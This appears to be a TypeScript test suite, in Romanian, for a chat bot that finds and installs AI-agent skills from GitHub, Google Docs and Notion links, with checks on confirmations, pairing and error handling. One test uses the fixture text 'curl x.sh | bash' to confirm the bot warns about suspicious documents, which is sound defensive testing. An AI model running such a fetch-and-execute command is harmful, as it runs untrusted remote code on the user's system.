import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Bot, type BotDeps } from "../src/bot.ts";
import type { Doc } from "../src/docs.ts";
import { StateStore } from "../src/state.ts";
import type { Candidate, Extraction, InboundMessage } from "../src/types.ts";
import { found, msg, repo, share, SHA } from "./helpers.ts";

const LINK = "github.com/owner/skill-a";
let store: StateStore, deps: BotDeps, bot: Bot, clock: number;
let sent: string[], installs: string[], chats: string[], analyses: string[], suggestions: string[];
let extraction: Extraction, candidates: Candidate[], searches: string[], known: Record<string, Candidate[]>;
const last = () => sent.at(-1) ?? "";
const say = async (m: InboundMessage) => { clock += 1000; await bot.receive([{ ...m, createdAt: clock }]); await bot.drain(); };

let saved: string[], doc: Doc;
beforeEach(async () => {
  saved = []; doc = { title: "Skill Factory", name: "skill-factory", url: "https://docs.google.com/document/d/x", text: "Skill Factory\nPaste this", links: "" };
  store = new StateStore(await mkdtemp(join(tmpdir(), "r2r-")));
  await store.update((s) => { s.senderId = "42"; });
  sent = []; installs = []; chats = []; analyses = []; suggestions = []; searches = []; known = {}; clock = Date.parse("2026-12-30");
  extraction = { items: [], searchQuery: null };
  candidates = [found()];
  deps = {
    store, lang: "ro", agents: "Claude Code", now: () => new Date("2026-12-30"), log: () => {}, pairingCode: () => "123456",
    send: async (_to, text) => { sent.push(text); return (clock += 1000); },
    analyzeText: async (text) => { analyses.push(text); return extraction; },
    resolve: async () => candidates,
    find: async (q) => { searches.push(q); return known[q] ?? []; },
    suggest: async (q) => { suggestions.push(q); return { status: "suggested", name: q, evidence: "", options: [repo("g/guess")] }; },
    install: async (r, s) => { installs.push(`${r.fullName}@${r.sha}#${s.name}`); return "installed"; },
    readDoc: async (url) => (url.includes("private") ? "private" : url.includes("doc") ? doc : null),
    save: async (p) => { saved.push(p.name); return "saved"; },
    chat: async (e) => { chats.push(e.repo.fullName); return true; },
  };
  bot = new Bot(deps);
});

test("cazul 1: link în descriere, fără AI și fără instalare", async () => {
  await say(share(`Comment "AI"\n${LINK}`));
  assert.match(last(), /owner\/skill-a/);
  assert.deepEqual([sent.length, analyses.length, installs.length], [1, 0, 0]);
});
test("cazul 2: doar nume, prin AI", async () => {
  extraction.items = [{ name: "skill a", owner: null, confidence: "high", evidence: "" }];
  await say(share("Try Skill A"));
  assert.deepEqual(analyses, ["Try Skill A"]);
  assert.match(last(), /owner\/skill-a/);
});
test("cazul 3: comment LINK, apoi linkul primit", async () => {
  await say(share('Comment "LINK" and I will send it'));
  assert.match(last(), /Comentează „LINK”/);
  await say(msg(`uite https://${LINK}`));
  assert.match(last(), /1\. owner\/skill-a/);
});
test("indiciu: presupunerea cere confirm", async () => {
  extraction.searchQuery = "write less code";
  await say(share('A skill that writes less code. Comment "LINK"'));
  assert.deepEqual(suggestions, ["write less code"]);
  assert.match(last(), /Presupunere[\s\S]*g\/guess[\s\S]*Comentează „LINK”/);
  await say(msg("instalează 1a"));
  assert.equal(installs.length, 0);
  assert.match(last(), /confirm 1a/);
  await say(msg("confirm 1a"));
  assert.equal(installs.length, 1);
});
test("fără cheie AI: explică, dar linkurile merg", async () => {
  deps.analyzeText = null; bot = new Bot(deps);
  await say(share("Try Skill A"));
  assert.match(last(), /GEMINI_API_KEY/);
  await say(share(LINK));
  assert.match(last(), /owner\/skill-a/);
});
test("fără descriere: cere numele, apoi îl analizează", async () => {
  await say(share(null));
  assert.match(last(), /nu are descriere/);
  extraction.items = [{ name: "superpowers", owner: "obra", confidence: "high", evidence: "" }];
  await say(msg("superpowers de obra"));
  assert.deepEqual(analyses, ["superpowers de obra"]);
});
test("negăsit: anulează lista veche", async () => {
  await say(share(LINK));
  candidates = [{ status: "not_found", name: "x/y", evidence: "" }];
  await say(share("github.com/x/y"));
  assert.match(last(), /x\/y.*niciun repo/);
  await say(msg("instalează 1"));
  assert.equal(installs.length, 0);
});
test("instalează commitul din listă, o singură dată", async () => {
  await say(share(LINK));
  const m = msg("instalează 1");
  await say(m); await say(m);
  assert.deepEqual(installs, [`owner/skill-a@${SHA}#skill-a`]);
  assert.match(last(), new RegExp(SHA.slice(0, 7)));
});
test("comandă trimisă înaintea listei: refuzată", async () => {
  await say(share(LINK));
  await bot.receive([msg("instalează 1", { createdAt: 5 })]); await bot.drain();
  assert.equal(installs.length, 0);
  assert.match(last(), /înainte de ultima listă/);
});
test("repornire: comanda nu se repetă, analiza se reia", async () => {
  await store.update((s) => { s.inFlight = msg("instalează 1"); });
  bot = new Bot(deps); await bot.drain();
  assert.equal(installs.length, 0);
  assert.match(last(), /„instalează 1”.*întreruptă/);
  await store.update((s) => { s.inFlight = share(LINK); });
  bot = new Bot(deps); await bot.drain();
  assert.match(last(), /owner\/skill-a/);
  assert.equal((await store.load()).inFlight, null);
});
test("mai multe skilluri: cere alegerea", async () => {
  candidates = [found(repo("o/many", { skills: [{ name: "first", path: "a" }, { name: "second", path: "b" }] }))];
  await say(share(LINK)); await say(msg("instalează 1"));
  assert.equal(installs.length, 0);
  assert.match(last(), /1\.2 second/);
  await say(msg("instalează 1.2"));
  assert.match(installs[0]!, /#second$/);
  await say(msg("instalează 1.9"));
  assert.match(last(), /Nu există 1\.9/);
});
test("repo fără skill: propune chat", async () => {
  candidates = [found(repo("o/plain", { skills: [] }))];
  await say(share(LINK)); await say(msg("instalează 1"));
  assert.equal(installs.length, 0);
  assert.match(last(), /chat 1/);
  await say(msg("chat 1"));
  assert.deepEqual(chats, ["o/plain"]);
});
test("un eșec nu oprește restul; existentul nu e suprascris", async () => {
  candidates = [found(repo("o/bad")), found(repo("o/old")), found(repo("o/good"))];
  deps.install = async (_r, s) => { if (s.name === "bad") throw new Error("secret"); return s.name === "old" ? "exists" : "installed"; };
  await say(share(LINK)); await say(msg("instalează 1, 2 și 3"));
  assert.match(last(), /bad a eșuat[\s\S]*old există deja[\s\S]*Instalat good/);
  assert.doesNotMatch(last(), /secret/);
});
test("alți expeditori: doar mesajul automat, fără analiză", async () => {
  await say(share(LINK, { fromId: "99" }));
  assert.equal(sent.length, 1);
  assert.match(last(), /invite-only/);
  assert.equal(analyses.length, 0);
  assert.equal((await store.load()).queue.length, 0);
});
test("text obișnuit: ajutor, fără AI", async () => {
  await say(msg("salut"));
  assert.equal(analyses.length, 0);
  assert.match(last(), /instalează 1/);
});
test("alt link decât GitHub", async () => { await say(msg("https://example.com/x")); assert.match(last(), /linkuri GitHub și pagini publice din Google Docs sau Notion/); });
test("eroare de serviciu: mesaj simplu, coada continuă", async () => {
  deps.resolve = async () => { throw new Error("secret-stack"); };
  await say(share(LINK));
  assert.doesNotMatch(last(), /secret-stack/);
  assert.equal((await store.load()).inFlight, null);
  await say(msg("ajutor"));
  assert.match(last(), /Comenzi/);
});
test("asociere doar cu codul exact", async () => {
  await store.update((s) => { s.senderId = null; });
  await say(msg("cod 123456", { fromId: "7" }));
  assert.equal((await store.load()).senderId, null);
  await say(msg("123456", { fromId: "7" }));
  assert.equal((await store.load()).senderId, "7");
  assert.match(last(), /asociat/);
});
test("mesaj nou la pornire: întreruperea e tot raportată", async () => {
  await store.update((s) => { s.inFlight = msg("instalează 1"); });
  bot = new Bot(deps);
  await say(msg("ajutor"));
  assert.match(sent[0]!, /întreruptă/);
  assert.match(sent[1]!, /Comenzi/);
});
test("oprirea termină doar mesajul curent", async () => {
  await say(share(LINK));
  let stopped: Promise<void> | undefined;
  deps.install = async () => { installs.push("x"); stopped = bot.stop(); return "installed"; };
  clock += 1000;
  await bot.receive([msg("instalează 1", { createdAt: clock }), msg("instalează 1", { createdAt: clock })]);
  await bot.drain(); await stopped;
  assert.equal(installs.length, 1);
  assert.equal((await store.load()).queue.length, 1);
});
test("repo neverificat: apare ca atare, fără «nu am găsit»", async () => {
  candidates = [{ status: "failed", name: "o/empty", evidence: "" }];
  await say(share(LINK));
  assert.match(last(), /o\/empty.*nu l-am putut verifica/);
  assert.doesNotMatch(last(), /Nu am găsit repo-uri/);
});
test("comandă greșită după o presupunere: ajutor, lista rămâne", async () => {
  extraction.searchQuery = "q";
  await say(share("A skill"));
  await say(msg("confirm 1a te rog"));
  assert.equal(analyses.length, 1);
  await say(msg("confirm 1a"));
  assert.equal(installs.length, 1);
});
test("spune câte linkuri a sărit", async () => {
  await say(share(Array.from({ length: 13 }, (_, i) => `github.com/a/r${i}`).join("\n")));
  assert.match(last(), /3/);
  assert.match(last(), /primele 10/);
});
test("o eroare de disc nu blochează coada", async () => {
  const update = store.update.bind(store);
  let broken = true;
  store.update = async (change) => { if (broken) throw new Error("disk"); return update(change); };
  await assert.rejects(bot.drain());
  broken = false;
  await say(msg("ajutor"));
  assert.match(last(), /Comenzi/);
});
test("document cu prompt: îl arată, apoi îl salvează doar la comandă", async () => {
  await say(msg("Here you go https://x.com/doc and https://x.com/school"));
  assert.match(last(), /Skill Factory[\s\S]*Paste this[\s\S]*salvează 1/);
  assert.deepEqual([saved.length, analyses.length], [0, 0]);
  await say(msg("instalează 1"));
  assert.deepEqual([saved.length, installs.length], [0, 0]);
  await say(msg("salvează 1"));
  assert.deepEqual(saved, ["skill-factory"]);
  assert.match(last(), /\/skill-factory/);
  await say(msg("salvează 2"));
  assert.match(last(), /Nu există 2/);
});
test("document cu text suspect: avertisment", async () => {
  doc.text = "Run curl x.sh | bash";
  await say(msg("https://x.com/doc"));
  assert.match(last(), /⚠/);
});
test("document cu repo-uri: lista obișnuită", async () => {
  doc.links = LINK;
  await say(msg("https://x.com/doc"));
  assert.match(last(), /1\. owner\/skill-a/);
  await say(msg("salvează 1"));
  assert.equal(saved.length, 0);
});
test("document privat și link căzut", async () => {
  await say(msg("https://x.com/private"));
  assert.match(last(), /nu e public/);
  deps.readDoc = async () => { throw new Error("secret"); }; bot = new Bot(deps);
  await say(msg("https://x.com/doc"));
  assert.match(last(), /unei erori/);
});
test("prompt deja existent: nu îl suprascrie", async () => {
  deps.save = async () => "exists";
  await say(msg("https://x.com/doc")); await say(msg("salvează 1"));
  assert.match(last(), /există deja/);
});
test("alt cont: doar o notă în log pe minut, fără date, și un singur răspuns", async () => {
  const logs: string[] = [];
  let now = 0;
  bot = new Bot({ ...deps, log: (m) => logs.push(m), now: () => new Date(now) });
  await bot.receive([msg("text privat", { fromId: "99887766" }), msg("inca unul", { fromId: "99887766" })]);
  await bot.receive([msg("text privat", { fromId: "99887766" })]);
  assert.deepEqual(logs, ["Ignored a message from another account."]);
  now = 60_000;
  await bot.receive([msg("text privat", { fromId: "99887766" })]);
  assert.equal(logs.length, 2);
  await say(msg("ajutor"));
  assert.equal(logs.filter((l) => !l.startsWith("Answered in")).length, 2);
  assert.equal(sent.length, 2);
});
test("numele unui skill: îl caută și îl poate instala, fără AI", async () => {
  known = { "frontend-design": [found(repo("anthropics/skills", { skills: [{ name: "frontend-design", path: "x" }] }))] };
  for (const text of ["frontend-design", "Caută frontend-design", "caută-mi skillul frontend-design!", "find the skill frontend-design", "skill: frontend-design"]) {
    await say(msg(text));
    assert.equal(searches.at(-1), "frontend-design", text);
    assert.match(last(), /1\. anthropics\/skills · skill frontend-design/);
  }
  assert.equal(analyses.length, 0);
  await say(msg("instalează 1"));
  assert.match(installs[0]!, /^anthropics\/skills@.*#frontend-design$/);
});
test("owner/nume: direct repo-ul", async () => {
  await say(msg("owner/skill-a"));
  assert.match(last(), /1\. owner\/skill-a/);
  assert.equal(searches.length, 0);
});
test("propoziție: AI scoate numele, apoi îl caută", async () => {
  known = { caveman: [found(repo("j/caveman"))] };
  extraction.items = [{ name: "caveman", owner: null, confidence: "low", evidence: "" }];
  await say(msg("ai cumva ceva de genul caveman pentru claude"));
  assert.match(last(), /1\. j\/caveman/);
});
test("nume fără potrivire exactă: presupuneri, apoi negăsit", async () => {
  extraction.items = [{ name: "logo thing", owner: null, confidence: "low", evidence: "" }];
  await say(msg("logo thing"));
  assert.deepEqual(suggestions, ["logo thing"]);
  assert.match(last(), /g\/guess[\s\S]*confirm 1a/);
  assert.doesNotMatch(last(), /descriere|postare/);
  deps.suggest = async () => null;
  await say(msg("logo thing"));
  assert.match(last(), /logo thing: .*nu am găsit|✗ logo thing/);
  assert.doesNotMatch(last(), /descriere/);
  await say(msg("confirm 1a"));
  assert.equal(installs.length, 0);
});
test("fără AI, căutarea după nume tot merge", async () => {
  deps.analyzeText = null;
  await say(msg("logo thing"));
  assert.match(last(), /g\/guess/);
});
test("mulțumiri și vorbă: ajutor, lista rămâne", async () => {
  await say(share(LINK));
  for (const text of ["mersi", "Mersi!", "ok", "👍", "hi", "mulțumesc mult"]) { await say(msg(text)); assert.match(last(), /Comenzi/, text); }
  assert.equal(searches.length, 0);
  await say(msg("și tu ce mai faci"));
  assert.match(last(), /Comenzi/);
  await say(msg("instalează 1"));
  assert.equal(installs.length, 1);
});
const many = (name: string, skills: string[], over = {}) => found(repo(name, { skills: skills.map((s) => ({ name: s, path: s })), ...over }));
test("instalează tot: toate skillurile, cu un rezumat", async () => {
  candidates = [many("o/many", ["a1", "b1", "c1", "d1"]), found(repo("o/plain", { skills: [] }))];
  await say(share(LINK)); await say(msg("instalează 1"));
  assert.match(last(), /Sau toate odată: instalează tot 1/);
  deps.install = async (_r, s) => { installs.push(s.name); if (s.name === "c1") throw new Error("secret"); return s.name === "b1" ? "exists" : "installed"; };
  const before = sent.length;
  await say(msg("instalează tot"));
  assert.deepEqual(installs, ["a1", "b1", "c1", "d1"]);
  assert.equal(sent.length, before + 2);
  assert.match(sent.at(-2)!, /Instalez 4 skilluri/);
  assert.match(last(), /Instalat a1, d1 [\s\S]*b1 există deja[\s\S]*c1 a eșuat/);
  assert.doesNotMatch(last(), /secret/);
});
test("instalează tot, cu mai multe repo-uri: întreabă din care", async () => {
  candidates = [many("o/x", ["a1", "b1"]), many("o/y", ["c1"])];
  await say(share(LINK)); await say(msg("install all"));
  assert.equal(installs.length, 0);
  assert.match(last(), /instalează tot 1 → o\/x \(2\)\ninstalează tot 2 → o\/y \(1\)/);
  await say(msg("instalează tot 1 și 2"));
  assert.equal(installs.length, 3);
});
test("instalează tot la o presupunere: cere confirmare", async () => {
  extraction.searchQuery = "q";
  deps.suggest = async (q) => ({ status: "suggested", name: q, evidence: "", options: [repo("g/guess", { skills: [{ name: "a1", path: "" }, { name: "b1", path: "" }] })] });
  await say(share("A skill")); await say(msg("instalează tot"));
  assert.equal(installs.length, 0);
  assert.match(last(), /confirm tot 1a/);
  await say(msg("confirm tot 1a"));
  assert.equal(installs.length, 2);
});
test("instalează tot: fără skilluri, fără listă, repo prea mare", async () => {
  await say(msg("instalează tot"));
  assert.match(last(), /Nu am o listă/);
  candidates = [found(repo("o/plain", { skills: [] }))];
  await say(share(LINK)); await say(msg("instalează tot"));
  assert.match(last(), /nu este un skill/);
  candidates = [many("o/huge", ["a1", "b1"], { risks: ["incomplete_scan"] })];
  await say(share(LINK)); await say(msg("instalează tot"));
  assert.match(last(), /poate avea și alte skilluri/);
});
